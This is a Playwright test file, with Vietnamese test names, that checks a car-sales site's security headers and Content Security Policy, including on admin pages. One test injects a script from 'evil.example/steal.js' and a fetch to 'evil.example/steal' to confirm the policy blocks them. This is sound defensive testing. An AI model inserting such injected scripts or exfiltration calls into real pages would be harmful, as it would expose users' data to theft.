import { expect, test, type Page } from "@playwright/test";
import { openHall } from "./helpers/hall";
import { ADMIN, GUEST_A, signIn } from "./helpers/supabase";

/** What the page's policy refused, as "directive address". */
async function watchRefusals(page: Page): Promise<string[]> {
  const refused: string[] = [];
  await page.exposeFunction("cspRefused", (what: string) => refused.push(what));
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (e) =>
      (window as unknown as { cspRefused(what: string): void }).cspRefused(
        `${e.effectiveDirective} ${e.blockedURI}`,
      ),
    );
  });
  return refused;
}

test("mọi trang và tệp đều có tiêu đề bảo mật", async ({ request }) => {
  for (const path of ["/", "/en/cars", "/api/cron/keepalive", "/icon.svg"]) {
    const headers = (await request.get(path)).headers();
    expect(headers["content-security-policy"], path).toContain(
      "frame-ancestors 'none'",
    );
    expect(headers["x-content-type-options"], path).toBe("nosniff");
  }
});

test("mã từ trang lạ bị chặn", async ({ page }) => {
  const refused = await watchRefusals(page);
  await page.goto("/cars");
  await page.evaluate(() => {
    const script = document.createElement("script");
    script.src = "https://evil.example/steal.js";
    document.head.append(script);
    void fetch("https://evil.example/steal").catch(() => {});
  });
  await expect
    .poll(() => refused.toSorted())
    .toEqual([
      "connect-src https://evil.example/steal",
      "script-src-elem https://evil.example/steal.js",
    ]);
});

test("chính sách không chặn thứ gì của trang", async ({ page }) => {
  const refused = await watchRefusals(page);
  await openHall(page);
  for (const path of ["/cars", "/cars/solvane-aria-gt-2025", "/login"]) {
    await page.goto(path);
    await page.waitForLoadState("networkidle");
  }
  await signIn(page, GUEST_A);
  await page.goto("/account/orders");
  await page.waitForLoadState("networkidle");
  expect(refused).toEqual([]);
});

test("chính sách không chặn thứ gì của trang quản trị", async ({ page }) => {
  const refused = await watchRefusals(page);
  await signIn(page, ADMIN);
  for (const path of ["/admin/cars", "/admin/hall", "/admin/orders"]) {
    await page.goto(path);
    await page.waitForLoadState("networkidle");
  }
  expect(refused).toEqual([]);
});
